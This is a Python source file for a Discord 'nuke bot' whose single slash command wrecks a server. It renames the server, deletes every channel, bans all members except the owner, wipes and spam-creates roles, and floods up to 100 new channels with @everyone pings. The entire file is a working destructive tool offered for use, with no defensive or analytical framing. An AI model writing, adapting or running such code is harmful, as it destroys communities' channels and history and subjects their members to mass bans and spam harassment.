# language: Python, file: main.py
# Jalapeno/Nyx Style Nuke Bot

import os
import discord
from discord import app_commands
from discord.ext import commands
import asyncio

TOKEN = os.getenv("DISCORD_TOKEN")

intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

@bot.event
async def on_ready():
    print(f"[+] Logged in as {bot.user} (ID: {bot.user.id})")
    try:
        synced = await bot.tree.sync()
        print(f"[+] Synced {len(synced)} slash command(s)")
    except Exception as e:
        print(f"[-] Failed to sync commands: {e}")
    print("[+] Ready to nuke.")

@bot.tree.command(name="nuke", description="Nukes the server instantly.")
@app_commands.checks.has_permissions(administrator=True)
async def nuke(interaction: discord.Interaction):
    embed = discord.Embed(
        title="☢️ NUKE INITIATED",
        description="Destroying the server.",
        color=discord.Color.dark_red()
    )
    await interaction.response.send_message(embed=embed, ephemeral=True)
    
    guild = interaction.guild

    # 1. Change Server Name (Classic Nuke Bot move)
    try:
        await guild.edit(name="☢️ NUKED BY METEOR ☢️")
    except:
        pass

    # 2. FAST DELETE: Wipe all channels instantly
    # We use return_exceptions=True so if one fails, it doesn't stop the rest
    delete_tasks = [channel.delete() for channel in guild.channels]
    await asyncio.gather(*delete_tasks, return_exceptions=True)

    # 3. BACKGROUND BAN WAVE
    # We spawn this in the background so it runs WHILE we are creating channels
    async def ban_wave():
        ban_tasks = []
        for member in guild.members:
            if member != guild.owner and member != bot.user:
                ban_tasks.append(member.ban(reason="Nuked by Meteor"))
        # Run bans in batches to avoid hitting the API limit instantly
        await asyncio.gather(*ban_tasks, return_exceptions=True)
    
    asyncio.create_task(ban_wave())

    # 4. BACKGROUND ROLE WIPE
    async def role_wipe():
        role_tasks = [role.delete() for role in guild.roles if role != guild.default_role and not role.managed]
        await asyncio.gather(*role_tasks, return_exceptions=True)
        
        # Create spam roles
        for i in range(20):
            try:
                await guild.create_role(name="☢️ NUKED ☢️", color=discord.Color.red())
            except:
                pass

    asyncio.create_task(role_wipe())

    # 5. CHANNEL SPAM & MASS PING LOOP
    # Loop 100 times. Discord.py will automatically handle the 429 rate limits
    # by pausing the loop and resuming when Discord allows it.
    for i in range(100):
        try:
            channel = await guild.create_text_channel(name=f"nuked-by-meteor-{i+1}")
            
            # Send multiple pings in the channel immediately
            ping_msg = "@everyone ☢️ **THIS SERVER HAS BEEN NUKED** ☢️\n" * 5
            await channel.send(ping_msg)
            
        except discord.Forbidden:
            break # Bot lost permissions
        except Exception as e:
            # If we hit a rate limit error, just wait and try the next one
            await asyncio.sleep(2)

@nuke.error
async def nuke_error(interaction: discord.Interaction, error: app_commands.AppCommandError):
    if isinstance(error, app_commands.MissingPermissions):
        await interaction.response.send_message("You need Administrator permissions to run this.", ephemeral=True)

if __name__ == "__main__":
    if not TOKEN:
        print("[-] ERROR: DISCORD_TOKEN environment variable is missing.")
    else:
        bot.run(TOKEN)
